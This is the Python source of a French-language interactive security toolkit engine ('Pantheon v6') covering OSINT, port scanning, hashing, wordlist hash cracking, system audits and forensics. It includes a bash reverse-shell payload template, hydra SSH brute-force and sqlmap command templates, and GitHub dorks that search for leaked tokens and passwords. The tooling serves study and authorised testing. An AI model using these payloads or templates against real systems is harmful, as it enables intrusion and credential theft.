#!/usr/bin/env python3
"""
Pantheon v6 — Moteur interactif universel.
Chaque outil du menu lance une session interactive reelle.
"""

from __future__ import annotations

import base64
import binascii
import collections
import getpass
import hashlib
import ipaddress
import json
import math
import os
import platform
import random
import re
import secrets
import socket
import ssl
import string
import subprocess
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime
from pathlib import Path
from typing import Any, Callable, Dict, List, Optional, Tuple

from rich import box
from rich.markup import escape
from rich.panel import Panel
from rich.prompt import Confirm, Prompt
from rich.table import Table
from rich.text import Text


class UniversalEngine:
    """Execute interactivement n'importe quel outil Pantheon."""

    SUBDOMAIN_WORDS = (
        "www", "mail", "ftp", "admin", "api", "dev", "staging", "test",
        "blog", "shop", "cdn", "vpn", "portal", "secure", "mx", "ns1", "ns2",
        "webmail", "smtp", "pop", "imap", "git", "gitlab", "jenkins", "ci",
    )

    def __init__(self, ctx: dict) -> None:
        self.ctx = ctx
        self.console = ctx["console"]
        self.clear = ctx["clear"]
        self.ok = ctx["ok"]
        self.err = ctx["err"]
        self.info = ctx["info"]
        self.warn = ctx["warn"]
        self.press_enter = ctx["press_enter"]
        self.run_cmd = ctx["run_cmd"]
        self.IS_LINUX = ctx["IS_LINUX"]
        self.IS_WINDOWS = ctx["IS_WINDOWS"]
        self.REPORT_DIR = ctx["REPORT_DIR"]

    # ── helpers ───────────────────────────────────────────────

    def _run(self, cmd: List[str], timeout: int = 15) -> Tuple[str, str, int]:
        return self.run_cmd(cmd, timeout=timeout)

    def _http_get(self, url: str, timeout: int = 10) -> Tuple[int, dict, str]:
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "Pantheon/6.0"})
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                headers = dict(resp.headers)
                body = resp.read(8000).decode("utf-8", "replace")
                return resp.status, headers, body
        except urllib.error.HTTPError as e:
            return e.code, dict(e.headers), e.read(4000).decode("utf-8", "replace")
        except Exception as e:
            return 0, {}, str(e)

    def _resolve(self, host: str) -> str:
        try:
            return socket.gethostbyname(host)
        except Exception:
            return host

    def _ping(self, host: str) -> bool:
        if self.IS_WINDOWS:
            _, _, rc = self._run(["ping", "-n", "1", "-w", "1500", host])
        else:
            _, _, rc = self._run(["ping", "-c", "1", "-W", "2", host])
        return rc == 0

    def _panel(self, title: str, body: str, color: str = "#00ff41") -> None:
        self.console.print(Panel(body[:12000], title=title, border_style=color))

    def _table(self, title: str, rows: List[Tuple[str, str]], color: str = "#00aaff") -> None:
        t = Table("Cle", "Valeur", box=box.SIMPLE_HEAVY, expand=True, header_style=f"bold {color}")
        for k, v in rows:
            t.add_row(k, escape(str(v)[:500]))
        self.console.print(Panel(t, title=title, border_style=color))

    def _exec_cmd_interactive(self, template: str, color: str) -> None:
        """Remplit TARGET/URL/FILE/HOST et execute si l'utilisateur confirme."""
        self.info("Variables: TARGET, HOST, URL, FILE, PORT, DOMAIN, TEXT")
        target = Prompt.ask("  [cyan]TARGET / HOST / DOMAIN[/cyan]", default="127.0.0.1").strip()
        url = Prompt.ask("  [cyan]URL (optionnel)[/cyan]", default=f"http://{target}").strip()
        file_p = Prompt.ask("  [cyan]FILE (optionnel)[/cyan]", default="").strip()
        port = Prompt.ask("  [cyan]PORT (optionnel)[/cyan]", default="80").strip()
        text = Prompt.ask("  [cyan]TEXT (optionnel)[/cyan]", default="test").strip()

        cmd_str = (
            template.replace("TARGET", target)
            .replace("HOST", target)
            .replace("DOMAIN", target)
            .replace("URL", url)
            .replace("FILE", file_p or ".")
            .replace("PORT", port)
            .replace("TEXT", text)
        )
        self.console.print()
        self._panel("Commande generee", f"[green]{escape(cmd_str)}[/green]", color)

        if not Confirm.ask("  [yellow]Executer cette commande ?[/yellow]", default=False):
            self.info("Commande copiable — non executee.")
            self.press_enter()
            return

        parts = cmd_str.split()
        if not parts:
            return
        out, err_out, rc = self._run(parts, timeout=60)
        body = out or err_out or f"(code {rc})"
        self._panel("Resultat", body, color)
        self.press_enter()

    def _scan_ports(self, host: str, ports: List[int]) -> List[Tuple[int, str]]:
        ip = self._resolve(host)
        open_ports: List[Tuple[int, str]] = []
        services = {21: "FTP", 22: "SSH", 80: "HTTP", 443: "HTTPS", 3306: "MySQL", 8080: "HTTP-Alt"}
        for port in ports:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(0.8)
                if s.connect_ex((ip, port)) == 0:
                    banner = ""
                    try:
                        s.send(b"\r\n")
                        banner = s.recv(64).decode("utf-8", "replace").strip()
                    except Exception:
                        pass
                    open_ports.append((port, banner or services.get(port, "")))
                s.close()
            except Exception:
                pass
        return open_ports

    # ── modes interactifs par categorie ───────────────────────

    def run_osint(self, num: int, label: str, color: str) -> None:
        ll = label.lower()
        target = Prompt.ask("  [cyan]IP ou domaine[/cyan]").strip()
        if not target:
            return
        rows: List[Tuple[str, str]] = [("Cible", target)]
        ip = self._resolve(target)
        rows.append(("IP", ip))
        rows.append(("Ping", "OK" if self._ping(ip) else "Timeout"))

        if "reverse" in ll or "ptr" in ll or num in (22,):
            try:
                rows.append(("Reverse DNS", socket.gethostbyaddr(ip)[0]))
            except Exception:
                rows.append(("Reverse DNS", "N/A"))

        if "geo" in ll or "ip" in ll or "location" in ll or num <= 30:
            try:
                with urllib.request.urlopen(
                    f"http://ip-api.com/json/{ip}?fields=status,country,city,isp,org,as",
                    timeout=8,
                ) as r:
                    geo = json.loads(r.read().decode())
                    if geo.get("status") == "success":
                        for k in ("country", "city", "isp", "org", "as"):
                            rows.append((k, geo.get(k, "")))
            except Exception:
                pass

        if "dns" in ll or "spf" in ll or "dmarc" in ll or "dkim" in ll or "srv" in ll:
            rtype = "ANY"
            if "spf" in ll:
                rtype = "TXT"
            elif "dmarc" in ll:
                target = f"_dmarc.{target.lstrip('_dmarc.')}"
                rtype = "TXT"
            elif "srv" in ll:
                rtype = "SRV"
            if self.IS_WINDOWS:
                out, _, _ = self._run(["nslookup", "-type=" + rtype, target])
            else:
                out, _, _ = self._run(["dig", "+short", rtype, target])
            rows.append((f"DNS {rtype}", out[:800] or "N/A"))

        if "whois" in ll or "registrar" in ll or "domain age" in ll:
            out, _, _ = self._run(["whois", target], timeout=15)
            rows.append(("WHOIS", (out[:600] + "...") if len(out) > 600 else out or "N/A"))

        if "subdomain" in ll or "typosquat" in ll or "similar" in ll or "brute" in ll:
            found = []
            domain = target if "." in target and not target.replace(".", "").isdigit() else target
            if "." in domain:
                for sub in self.SUBDOMAIN_WORDS[:20]:
                    fqdn = f"{sub}.{domain.split('.', 1)[-1] if domain.count('.') > 1 else domain}"
                    try:
                        socket.gethostbyname(fqdn)
                        found.append(fqdn)
                    except Exception:
                        pass
            rows.append(("Sous-domaines trouves", ", ".join(found) or "aucun (wordlist courte)"))

        if "email" in ll or "hunter" in ll:
            domain = target if "." in target else f"{target}.com"
            rows.append(("Format email probable", f"contact@{domain}, admin@{domain}, info@{domain}"))

        if "shodan" in ll or "censys" in ll or "fofa" in ll or "zoomeye" in ll:
            q = f"hostname:{target}"
            rows.append(("Requete Shodan", q))
            rows.append(("Lien", f"https://www.shodan.io/search?query={urllib.parse.quote(q)}"))

        if "github" in ll or "dork" in ll:
            d = f'site:github.com "{target}" password OR token OR .env'
            rows.append(("GitHub dork", d))
            rows.append(("Lien", f"https://github.com/search?q={urllib.parse.quote(d)}"))

        if "certificate" in ll or "transparency" in ll:
            url = f"https://crt.sh/?q={urllib.parse.quote(target)}&output=json"
            try:
                with urllib.request.urlopen(url, timeout=10) as r:
                    data = json.loads(r.read().decode())[:5]
                    names = [d.get("name_value", "") for d in data]
                    rows.append(("crt.sh (5 premiers)", "\n".join(names) or "N/A"))
            except Exception as e:
                rows.append(("crt.sh", str(e)))

        self._table(f"[{num}] {label}", rows, color)
        self.press_enter()

    def run_network(self, num: int, label: str, color: str) -> None:
        ll = label.lower()
        target = Prompt.ask("  [cyan]Cible (IP/domaine)[/cyan]", default="127.0.0.1").strip()
        if not target:
            return

        if "traceroute" in ll or "hop" in ll or "latence" in ll:
            if self.IS_WINDOWS:
                out, _, _ = self._run(["tracert", "-d", target], timeout=45)
            else:
                out, _, _ = self._run(["traceroute", "-m", "15", target], timeout=45)
            self._panel("Traceroute", out or "N/A", color)
            self.press_enter()
            return

        if "interface" in ll or "arp" in ll or "netstat" in ll or "connexion" in ll:
            if "arp" in ll:
                cmd = ["arp", "-a"] if self.IS_WINDOWS else ["ip", "neigh"]
            elif "interface" in ll:
                cmd = ["ipconfig", "/all"] if self.IS_WINDOWS else ["ip", "addr"]
            else:
                cmd = ["netstat", "-ano"] if self.IS_WINDOWS else ["ss", "-tnp"]
            out, _, _ = self._run(cmd)
            self._panel(label, out[:10000] or "N/A", color)
            self.press_enter()
            return

        if "route" in ll or "bgp" in ll:
            cmd = ["route", "print"] if self.IS_WINDOWS else ["ip", "route"]
            out, _, _ = self._run(cmd)
            self._panel("Routes", out[:8000], color)
            self.press_enter()
            return

        if "ping sweep" in ll or "sweep" in ll:
            base = Prompt.ask("  [cyan]Plage CIDR[/cyan]", default="192.168.1.0/24")
            try:
                net = ipaddress.ip_network(base, strict=False)
                alive = []
                for ip in list(net.hosts())[:50]:
                    if self._ping(str(ip)):
                        alive.append(str(ip))
                self._table("Ping sweep", [("Actifs", ", ".join(alive) or "aucun")], color)
            except Exception as e:
                self.err(str(e))
            self.press_enter()
            return

        # Port scan par defaut reseau
        ports_str = Prompt.ask(
            "  [cyan]Ports[/cyan]",
            default="21,22,23,25,53,80,110,143,443,445,3306,3389,8080",
        )
        ports: List[int] = []
        for p in ports_str.split(","):
            p = p.strip()
            if p.isdigit():
                ports.append(int(p))
        open_p = self._scan_ports(target, ports or [80, 443])
        rows = [(str(p), b or "ouvert") for p, b in open_p]
        if not rows:
            rows = [("Resultat", "Aucun port ouvert detecte")]
        self._table(f"Scan {target}", rows, color)
        self.press_enter()

    def run_crypto(self, num: int, label: str, color: str) -> None:
        ll = label.lower()
        if "fichier" in ll or "file" in ll or "integrite" in ll:
            path = Path(Prompt.ask("  [cyan]Fichier[/cyan]").strip().strip('"'))
            if not path.is_file():
                self.err("Fichier introuvable")
                self.press_enter()
                return
            rows = []
            for algo in ("md5", "sha1", "sha256", "sha512"):
                h = hashlib.new(algo)
                with open(path, "rb") as f:
                    for chunk in iter(lambda: f.read(65536), b""):
                        h.update(chunk)
                rows.append((algo.upper(), h.hexdigest()))
            self._table("Hashes fichier", rows, color)
            self.press_enter()
            return

        if "base64" in ll:
            mode = Prompt.ask("  Mode", choices=["encode", "decode"], default="encode")
            text = Prompt.ask("  Texte").strip()
            out = base64.b64encode(text.encode()).decode() if mode == "encode" else base64.b64decode(text).decode("utf-8", "replace")
            self._panel("Base64", out, color)
            self.press_enter()
            return

        if "hex" in ll:
            mode = Prompt.ask("  Mode", choices=["encode", "decode"], default="encode")
            text = Prompt.ask("  Texte").strip()
            out = text.encode().hex() if mode == "encode" else bytes.fromhex(text.replace(" ", "")).decode("utf-8", "replace")
            self._panel("Hex", out, color)
            self.press_enter()
            return

        if "rot" in ll or "caesar" in ll or "vigen" in ll:
            text = Prompt.ask("  Texte").strip()
            shift = int(Prompt.ask("  Decalage", default="13"))
            if "vigen" in ll:
                key = Prompt.ask("  Cle").strip().upper()
                out = []
                ki = 0
                for ch in text:
                    if ch.isalpha():
                        base = ord("A") if ch.isupper() else ord("a")
                        k = ord(key[ki % len(key)]) - ord("A")
                        out.append(chr((ord(ch) - base + k) % 26 + base))
                        ki += 1
                    else:
                        out.append(ch)
                result = "".join(out)
            else:
                result = "".join(
                    chr((ord(c) - 97 + shift) % 26 + 97) if c.islower()
                    else chr((ord(c) - 65 + shift) % 26 + 65) if c.isupper()
                    else c
                    for c in text
                )
            self._panel("Chiffre", result, color)
            self.press_enter()
            return

        if "hmac" in ll:
            text = Prompt.ask("  Texte").strip()
            key = Prompt.ask("  Cle HMAC").strip()
            import hmac
            rows = [(a, hmac.new(key.encode(), text.encode(), a).hexdigest()) for a in ("sha256", "sha512")]
            self._table("HMAC", rows, color)
            self.press_enter()
            return

        if "frequence" in ll or "frequency" in ll or "cryptanalyse" in ll:
            text = Prompt.ask("  Texte chiffre").strip()
            cnt = collections.Counter(c.lower() for c in text if c.isalpha())
            rows = [(k, str(v)) for k, v in cnt.most_common(10)]
            self._table("Analyse frequentielle", rows, color)
            self.press_enter()
            return

        if "random" in ll or "cle" in ll or "key gen" in ll:
            n = int(Prompt.ask("  Octets", default="32"))
            self._panel("Cle aleatoire", secrets.token_hex(n), color)
            self.press_enter()
            return

        if "crc" in ll:
            text = Prompt.ask("  Texte").strip()
            crc = binascii.crc32(text.encode()) & 0xFFFFFFFF
            self._panel("CRC32", hex(crc), color)
            self.press_enter()
            return

        # Hash texte par defaut
        text = Prompt.ask("  [cyan]Texte a hasher[/cyan]").strip()
        if not text:
            return
        rows = []
        for algo in ("md5", "sha1", "sha224", "sha256", "sha384", "sha512", "blake2b"):
            try:
                rows.append((algo.upper(), hashlib.new(algo, text.encode()).hexdigest()))
            except Exception:
                pass
        self._table("Hashes", rows, color)
        self.press_enter()

    def run_web(self, num: int, label: str, color: str) -> None:
        ll = label.lower()
        url = Prompt.ask("  [cyan]URL[/cyan]", default="https://example.com").strip()
        if not url.startswith("http"):
            url = "https://" + url

        if "robots" in ll:
            base = url.rstrip("/")
            code, _, body = self._http_get(f"{base}/robots.txt")
            self._panel(f"robots.txt ({code})", body, color)
            self.press_enter()
            return

        if "sitemap" in ll:
            base = url.rstrip("/")
            code, _, body = self._http_get(f"{base}/sitemap.xml")
            self._panel(f"sitemap ({code})", body[:8000], color)
            self.press_enter()
            return

        if "jwt" in ll:
            token = Prompt.ask("  JWT token", default=url).strip()
            parts = token.split(".")
            if len(parts) != 3:
                self.err("JWT invalide")
            else:
                for name, part in (("Header", parts[0]), ("Payload", parts[1])):
                    pad = "=" * (-len(part) % 4)
                    dec = base64.urlsafe_b64decode(part + pad).decode("utf-8", "replace")
                    self._panel(name, dec, color)
            self.press_enter()
            return

        if "cors" in ll or "cookie" in ll or "header" in ll or "csp" in ll or "http" in ll:
            code, headers, body = self._http_get(url)
            rows = [(f"HTTP {code}", "")]
            for k, v in headers.items():
                rows.append((k, v[:200]))
            if "csp" in ll:
                rows.append(("Analyse CSP", headers.get("Content-Security-Policy", "absent")))
            self._table(f"Headers {url}", rows, color)
            self.press_enter()
            return

        if "method" in ll:
            methods = ["GET", "HEAD", "OPTIONS", "POST"]
            rows = []
            for m in methods:
                try:
                    req = urllib.request.Request(url, method=m, headers={"User-Agent": "Pantheon/6"})
                    with urllib.request.urlopen(req, timeout=8) as r:
                        rows.append((m, str(r.status)))
                except Exception as e:
                    rows.append((m, str(e)[:80]))
            self._table("Methodes HTTP", rows, color)
            self.press_enter()
            return

        # Fetch generique
        code, headers, body = self._http_get(url)
        rows = [("Status", str(code)), ("Server", headers.get("Server", "?")), ("Length", str(len(body)))]
        self._table("Web fetch", rows, color)
        if body:
            self._panel("Extrait body", body[:3000], color)
        self.press_enter()

    def run_system(self, num: int, label: str, color: str) -> None:
        ll = label.lower()
        rows: List[Tuple[str, str]] = []

        if "process" in ll or "suspect" in ll:
            if self.IS_WINDOWS:
                out, _, _ = self._run(["tasklist"])
            else:
                out, _, _ = self._run(["ps", "aux", "--sort=-%cpu"])
            self._panel("Processus", out[:12000], color)
            self.press_enter()
            return

        if "suid" in ll or "sgid" in ll or "writable" in ll:
            if self.IS_WINDOWS:
                self.warn("Audit SUID specifique Linux — affichage ACL locale")
                out, _, _ = self._run(["icacls", "C:\\"])
            else:
                out, _, _ = self._run(["find", "/", "-perm", "-4000", "-type", "f", "2>/dev/null"], timeout=45)
            self._panel("Fichiers sensibles", out[:8000] or "N/A", color)
            self.press_enter()
            return

        if "cron" in ll:
            if self.IS_WINDOWS:
                out, _, _ = self._run(["schtasks", "/query", "/fo", "LIST"])
            else:
                out, _, _ = self._run(["crontab", "-l"])
                out2, _, _ = self._run(["ls", "-la", "/etc/cron.d"])
                out = (out or "") + "\n" + (out2 or "")
            self._panel("Crontabs", out[:8000], color)
            self.press_enter()
            return

        if "ssh" in ll:
            if self.IS_LINUX:
                out, _, _ = self._run(["grep", "-E", "^(PermitRootLogin|PasswordAuthentication|Port)", "/etc/ssh/sshd_config"])
                self._panel("SSH config", out or "N/A", color)
            else:
                self.info("Verifiez OpenSSH Server sur Windows")
            self.press_enter()
            return

        if "sudo" in ll:
            out, err_out, rc = self._run(["sudo", "-n", "-l"])
            self._panel("Sudo -l", out or err_out or f"code {rc}", color)
            self.press_enter()
            return

        if "docker" in ll:
            out, _, _ = self._run(["docker", "ps", "-a"])
            self._panel("Docker", out or "docker non installe", color)
            self.press_enter()
            return

        if "service" in ll or "systemd" in ll:
            if self.IS_WINDOWS:
                out, _, _ = self._run(["sc", "query", "type=", "service", "state=", "all"])
            else:
                out, _, _ = self._run(["systemctl", "list-units", "--type=service", "--state=running"])
            self._panel("Services", out[:10000], color)
            self.press_enter()
            return

        # Audit OS general
        rows = [
            ("OS", f"{platform.system()} {platform.release()}"),
            ("Machine", platform.machine()),
            ("Hostname", socket.gethostname()),
            ("User", os.getenv("USER") or os.getenv("USERNAME") or "?"),
            ("Python", platform.python_version()),
        ]
        if self.IS_LINUX:
            out, _, _ = self._run(["uname", "-a"])
            rows.append(("uname", out))
        self._table("Audit systeme", rows, color)
        self.press_enter()

    def run_password(self, num: int, label: str, color: str) -> None:
        ll = label.lower()
        if "gener" in ll or "passphrase" in ll or "diceware" in ll:
            n = int(Prompt.ask("  Longueur", default="20"))
            chars = string.ascii_letters + string.digits + "!@#$%^&*"
            pwd = "".join(secrets.choice(chars) for _ in range(n))
            self._panel("Mot de passe genere", pwd, color)
            self.press_enter()
            return

        if "crack" in ll or "wordlist" in ll or "mutation" in ll or "mask" in ll:
            h = Prompt.ask("  Hash a tester").strip().lower()
            wl = Prompt.ask("  Wordlist (mots separes par virgule)", default="password,admin,123456,test,root").split(",")
            found = None
            for mode, algo in [("md5", "md5"), ("sha1", "sha1"), ("sha256", "sha256")]:
                if mode in ll or not any(x in ll for x in ("md5", "sha1", "sha256")):
                    for w in wl:
                        w = w.strip()
                        if hashlib.new(algo, w.encode()).hexdigest() == h:
                            found = (algo, w)
                            break
                if found:
                    break
            if found:
                self.ok(f"Trouve: {found[1]} ({found[0]})")
            else:
                self.warn("Non trouve dans la wordlist courte")
            self.press_enter()
            return

        if "entrop" in ll or "complex" in ll or "force" in ll or "analys" in ll:
            pwd = getpass.getpass("  Mot de passe: ")
            score = sum([
                len(pwd) >= 12,
                bool(re.search(r"[a-z]", pwd)),
                bool(re.search(r"[A-Z]", pwd)),
                bool(re.search(r"\d", pwd)),
                bool(re.search(r"[^a-zA-Z0-9]", pwd)),
            ])
            self._table("Analyse", [("Score /5", str(score)), ("Longueur", str(len(pwd)))], color)
            self.press_enter()
            return

        if "ident" in ll or "hash ident" in ll:
            h = Prompt.ask("  Hash").strip()
            guess = "inconnu"
            if len(h) == 32:
                guess = "MD5"
            elif len(h) == 40:
                guess = "SHA1"
            elif len(h) == 64:
                guess = "SHA256"
            self._panel("Identificateur", guess, color)
            self.press_enter()
            return

        self.run_password_gen(color)
        self.press_enter()

    def run_password_gen(self, color: str) -> None:
        n = int(Prompt.ask("  Longueur", default="20"))
        chars = string.ascii_letters + string.digits + "!@#$%^&*"
        pwd = "".join(secrets.choice(chars) for _ in range(n))
        self._panel("Mot de passe genere", pwd, color)

    def run_stego_forensics(self, num: int, label: str, color: str) -> None:
        ll = label.lower()
        path_s = Prompt.ask("  [cyan]Chemin fichier[/cyan]").strip().strip('"')
        path = Path(path_s)
        if not path.is_file():
            self.err("Fichier introuvable")
            self.press_enter()
            return

        rows = [("Fichier", str(path)), ("Taille", f"{path.stat().st_size:,} octets")]
        out, _, _ = self._run(["file", str(path)])
        rows.append(("Type", out or path.suffix))

        for algo in ("md5", "sha256"):
            h = hashlib.new(algo)
            with open(path, "rb") as f:
                for chunk in iter(lambda: f.read(8192), b""):
                    h.update(chunk)
            rows.append((algo.upper(), h.hexdigest()))

        if "string" in ll or "extract" in ll or "binwalk" in ll or "metadata" in ll:
            s_out, _, _ = self._run(["strings", "-n", "6", str(path)])
            sample = "\n".join(s_out.splitlines()[:30])
            rows.append(("Strings (30 lignes)", sample or "N/A"))

        if "entrop" in ll or "lsb" in ll or "analys" in ll:
            data = path.read_bytes()
            cnt = collections.Counter(data)
            ent = -sum((c / len(data)) * math.log2(c / len(data)) for c in cnt.values()) if data else 0
            rows.append(("Entropie Shannon", f"{ent:.4f}"))

        if "timeline" in ll or "mtime" in ll or "recent" in ll:
            st = path.stat()
            rows.append(("mtime", datetime.fromtimestamp(st.st_mtime).isoformat()))
            rows.append(("ctime", datetime.fromtimestamp(st.st_ctime).isoformat()))

        self._table(label, rows, color)

        if "steghide" in ll or "binwalk" in ll:
            cmd = "steghide info " + str(path) if "steghide" in ll else "binwalk " + str(path)
            if Confirm.ask(f"  Executer: {cmd} ?", default=False):
                out, err_out, _ = self._run(cmd.split())
                self._panel("Sortie", out or err_out, color)

        self.press_enter()

    def run_ctf(self, num: int, label: str, color: str) -> None:
        ll = label.lower()
        if "rail" in ll:
            text = Prompt.ask("  Texte").strip()
            rails = int(Prompt.ask("  Rails", default="3"))
            fence = [[] for _ in range(rails)]
            rail, d = 0, 1
            for ch in text:
                fence[rail].append(ch)
                rail += d
                if rail == 0 or rail == rails - 1:
                    d = -d
            self._panel("Rail fence decode", "".join("".join(row) for row in fence), color)
            self.press_enter()
            return

        if "bacon" in ll:
            text = Prompt.ask("  Code Bacon (A/B)").strip().upper()
            alpha = "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
            out = []
            for i in range(0, len(text) - 4, 5):
                chunk = text[i:i + 5]
                val = int(chunk.replace("A", "0").replace("B", "1"), 2)
                if val < 26:
                    out.append(alpha[val])
            self._panel("Bacon", "".join(out), color)
            self.press_enter()
            return

        if "morse" in ll or "tap" in ll:
            morse = Prompt.ask("  Morse (. - / espace)").strip()
            table = {
                ".-": "A", "-...": "B", "-.-.": "C", "-..": "D", ".": "E",
                "..-.": "F", "--.": "G", "....": "H", "..": "I", ".---": "J",
            }
            words = []
            for w in morse.split("/"):
                letters = []
                for code in w.strip().split():
                    letters.append(table.get(code, "?"))
                words.append("".join(letters))
            self._panel("Decode", " ".join(words), color)
            self.press_enter()
            return

        if "shellcode" in ll or "reverse shell" in ll:
            host = Prompt.ask("  IP lab (127.0.0.1 uniquement pour test local)", default="127.0.0.1")
            port = Prompt.ask("  Port", default="4444")
            self.warn("Usage educatif / lab autorise uniquement")
            self._panel(
                "Payload bash (lab)",
                f"bash -i >& /dev/tcp/{host}/{port} 0>&1",
                color,
            )
            self.press_enter()
            return

        # Caesar / freq fallback
        self.run_crypto(num, label, color)

    def run_command_tool(self, num: int, label: str, color: str) -> None:
        """Genere et execute une commande selon le label."""
        ll = label.lower()
        templates = [
            (r"nmap", "nmap -sV -p- TARGET"),
            (r"masscan", "masscan -p1-65535 TARGET --rate 1000"),
            (r"nikto", "nikto -h URL"),
            (r"gobuster|dir.*brute", "gobuster dir -u URL -w /usr/share/wordlists/dirb/common.txt"),
            (r"sqlmap", "sqlmap -u URL --batch"),
            (r"hydra|spray", "hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://TARGET"),
            (r"whois", "whois TARGET"),
            (r"dig|dns", "dig +short ANY TARGET"),
            (r"openssl|ssl|tls|cert", "openssl s_client -connect TARGET:443 -servername TARGET </dev/null"),
            (r"strings", "strings -n 8 FILE | head -50"),
            (r"binwalk", "binwalk FILE"),
            (r"steghide", "steghide info FILE"),
            (r"trivy", "trivy image TARGET"),
            (r"gitleaks|secret", "gitleaks detect --source . -v"),
            (r"tcpdump", "tcpdump -i any -nn port PORT -c 20"),
            (r"curl", "curl -I URL"),
            (r"wget", "wget -S --spider URL"),
        ]
        template = None
        for pat, tpl in templates:
            if re.search(pat, ll):
                template = tpl
                break
        if not template:
            template = Prompt.ask(
                "  [cyan]Commande (TARGET URL FILE PORT)[/cyan]",
                default="echo Pantheon TARGET",
            )
        self._exec_cmd_interactive(template, color)

    def run_cidr(self, num: int, label: str, color: str) -> None:
        cidr = Prompt.ask("  [cyan]CIDR[/cyan]", default="192.168.1.0/24")
        try:
            net = ipaddress.ip_network(cidr, strict=False)
            rows = [
                ("Reseau", str(net)),
                ("Broadcast", str(net.broadcast_address)),
                ("Hotes", str(net.num_addresses - 2)),
                ("Plage", f"{net[0]} - {net[-1]}"),
            ]
            self._table("CIDR", rows, color)
        except Exception as e:
            self.err(str(e))
        self.press_enter()

    def run(self, num: int, label: str, cat_id: str, catname: str, color: str) -> None:
        self.clear()
        self.console.print()
        self.console.print(Panel(
            Text(f"  [{num}]  {label}  ", style=f"bold {color}"),
            subtitle=f"{catname} — mode interactif",
            border_style=color,
            padding=(0, 2),
        ))
        self.console.print()

        ll = label.lower()
        try:
            if cat_id == "osint" or cat_id == "intel" or cat_id == "social":
                self.run_osint(num, label, color)
            elif cat_id == "network" or cat_id == "wireless" or cat_id == "cloud":
                if "cidr" in ll or "range" in ll:
                    self.run_cidr(num, label, color)
                else:
                    self.run_network(num, label, color)
            elif cat_id == "crypto":
                self.run_crypto(num, label, color)
            elif cat_id == "web":
                self.run_web(num, label, color)
            elif cat_id == "system" or cat_id == "privesc" or cat_id == "ad" or cat_id == "evasion":
                self.run_system(num, label, color)
            elif cat_id == "passwords":
                self.run_password(num, label, color)
            elif cat_id in ("stego", "forensics", "logs"):
                self.run_stego_forensics(num, label, color)
            elif cat_id == "ctf":
                self.run_ctf(num, label, color)
            elif cat_id in ("exploit", "mobile", "hardware", "threat", "devsecops", "reporting"):
                self.run_command_tool(num, label, color)
            else:
                self.run_command_tool(num, label, color)
        except KeyboardInterrupt:
            self.console.print()
            self.warn("Interrompu")
            self.press_enter()


def make_universal_handler(num: int, label: str, cat_id: str, catname: str, color: str, ctx: dict) -> Callable:
    engine = UniversalEngine(ctx)

    def handler() -> None:
        engine.run(num, label, cat_id, catname, color)

    return handler


def build_all_interactive_handlers(categories: list, ctx: dict, skip_keys: set) -> Dict[str, Callable]:
    """Cree un handler interactif pour chaque outil non deja dans skip_keys."""
    out: Dict[str, Callable] = {}
    for cat in categories:
        for num, label in cat["tools"]:
            key = str(num)
            if key not in skip_keys:
                out[key] = make_universal_handler(
                    num, label, cat["id"], cat["name"], cat["color"], ctx
                )
    return out
